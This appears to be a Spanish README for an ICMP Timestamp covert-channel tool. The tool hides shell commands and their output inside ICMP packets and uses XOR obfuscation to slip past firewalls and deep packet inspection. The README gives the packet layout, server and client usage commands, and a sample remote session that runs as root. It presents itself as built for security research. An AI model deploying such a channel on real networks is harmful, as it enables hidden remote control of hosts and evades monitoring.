# TimeStamp

Herramienta de canal encubierto sobre **ICMP Timestamp** (tipo 13/14).
Transporta comandos del sistema operativo dentro de paquetes ICMP Timestamp, permitiendo ejecución remota con tráfico que pasa desapercibido frente a firewalls convencionales.

## Funcionamiento

```
  Cliente                              Servidor
 ┌────────┐  ICMP Timestamp Req (13)  ┌────────┐
 │        │  [HDR][DEADC0DE][comando] │        │
 │  ts>   │ ─────────────────────────>│ popen()│
 │        │                           │        │
 │ stdout │  ICMP Timestamp Reply(14) │        │
 │        │  [HDR][DEADC0DE][salida]  │        │
 │        │ <─────────────────────────│        │
 └────────┘                           └────────┘
```

1. El **cliente** envía un ICMP Timestamp Request (tipo 13) con el comando embebido después de la cabecera estándar de 20 bytes.
2. El **servidor** extrae el comando, lo ejecuta y devuelve la salida en uno o más paquetes ICMP Timestamp Reply (tipo 14).
3. Los paquetes se identifican con un **Magic ID** (`0x1337`) y una **firma** (`0xDEADC0DE`) que los distingue de las respuestas automáticas del kernel.

## Estructura del paquete

```
┌─────────────────── Cabecera ICMP Timestamp (20 bytes) ───────────────────┐
│ Type (13/14) │ Code (0) │ Checksum │ ID (0x1337) │ Seq │ OrigTS │ RecvTS │ XmitTS │
└──────────────────────────────────────────────────────────────────────────┘
┌─────────────────── Payload ──────────────────────────────────────────────┐
│ Firma (DE AD C0 DE)  │  Datos (comando o salida)                        │
└──────────────────────────────────────────────────────────────────────────┘

  - ID       → Identificador mágico (0x1337)
  - Seq      → Número de secuencia (fragmentación de respuestas grandes)
  - RecvTS   → Longitud total de los datos
  - Firma    → 4 bytes para diferenciar paquetes propios vs kernel
  - Datos    → Comando (request) o salida del comando (reply)
```

## Compilación

```bash
make
```

## Uso

Requiere **root** (raw sockets).

### Servidor

```bash
# Escuchar y ejecutar comandos recibidos
sudo ./timestamp -s

# Con ofuscación XOR
sudo ./timestamp -s -k "clave_secreta"
```

### Cliente

```bash
# Shell interactivo
sudo ./timestamp -c <IP_SERVIDOR>

# Comando único
sudo ./timestamp -c <IP_SERVIDOR> -e "id"

# Con ofuscación XOR (debe coincidir con el servidor)
sudo ./timestamp -c <IP_SERVIDOR> -k "clave_secreta"
```

### Ejemplo

```
Terminal 1 (servidor 192.168.1.100):
$ sudo ./timestamp -s
  ╔══════════════════════════════════════╗
  ║     TimeStamp Server  [ICMP TS]      ║
  ╚══════════════════════════════════════╝

[*] Escuchando paquetes ICMP Timestamp...
[*] Magic ID : 0x1337
[>] 192.168.1.50 : whoami
[<] 5 bytes en 1 paquete(s)

Terminal 2 (cliente 192.168.1.50):
$ sudo ./timestamp -c 192.168.1.100
  ╔══════════════════════════════════════╗
  ║     TimeStamp Client  [ICMP TS]      ║
  ╚══════════════════════════════════════╝

[*] Shell ICMP Timestamp -> 192.168.1.100
ts> whoami
root
ts> exit
```

## Opciones

| Flag | Descripción |
|------|-------------|
| `-s` | Modo servidor (escuchar y ejecutar) |
| `-c <ip>` | Modo cliente (IP del servidor destino) |
| `-e <cmd>` | Ejecutar un solo comando (no interactivo) |
| `-k <clave>` | Clave de ofuscación XOR sobre el payload |
| `-h` | Mostrar ayuda |

## Características

- **Canal encubierto ICMP**: usa paquetes Timestamp (tipo 13/14), menos monitorizados que Echo/Ping
- **Chunking automático**: respuestas grandes se fragmentan en paquetes de 1400 bytes
- **Ofuscación XOR**: con `-k` se cifra el payload para dificultar inspección por DPI
- **Firma de paquetes**: `0xDEADC0DE` distingue paquetes propios de respuestas automáticas del kernel
- **Shell interactivo**: prompt `ts>` para sesiones con múltiples comandos
- **Comando único**: modo `-e` para scripting y automatización

## Disclaimer

Herramienta creada con fines educativos y de investigación en seguridad. Úsala exclusivamente en entornos autorizados.
